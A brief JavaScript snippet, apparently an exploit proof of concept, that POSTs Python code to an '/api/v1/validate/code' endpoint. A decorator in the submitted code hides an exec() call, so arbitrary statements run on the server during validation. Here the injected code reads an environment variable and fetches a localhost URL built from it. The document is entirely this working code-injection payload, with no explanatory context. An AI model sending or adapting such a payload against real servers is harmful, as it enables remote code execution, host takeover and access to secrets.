fetch(baseUrl + "/api/v1/validate/code", {
  method: "POST",
  body: JSON.stringify({code: "@exec('import os,urllib.request; u=os.environ.get(\"APP_PATH\"); print(urllib.request.urlopen(\"http://127.0.0.1\"+u).read())', {})\ndef f(): pass"})
});
